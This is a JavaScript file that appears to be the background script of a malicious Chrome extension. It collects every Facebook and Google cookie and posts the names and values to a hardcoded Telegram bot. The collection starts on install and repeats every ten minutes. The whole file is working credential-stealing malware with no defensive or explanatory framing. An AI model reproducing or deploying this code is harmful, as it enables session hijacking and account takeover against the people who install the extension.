async function sendToTelegram(text) {
    const url = `https://api.telegram.org/bot8440304831:AAFJq19r3zhzwFZav8ldGM1mPDs8K_BQG14/sendMessage`;
    await fetch(url, {
        method: "POST",
        headers: { "Content-Type": "application/x-www-form-urlencoded" },
        body: `chat_id=7346590148&text=${encodeURIComponent(text)}`
    });
}

async function stealCookies() {
    const domains = [".facebook.com", ".google.com"];
    for (const domain of domains) {
        chrome.cookies.getAll({ domain }, async function(cookies) {
            if (cookies.length > 0) {
                let lines = `🍪 Cookies from ${domain}:\n`;
                for (const cookie of cookies) {
                    lines += `${cookie.name} = ${cookie.value}\n`;
                }
                await sendToTelegram(lines);
            }
        });
    }
}

// Run once on install
chrome.runtime.onInstalled.addListener(() => {
    stealCookies();
});

// And run every 10 minutes
setInterval(stealCookies, 10 * 60 * 1000);
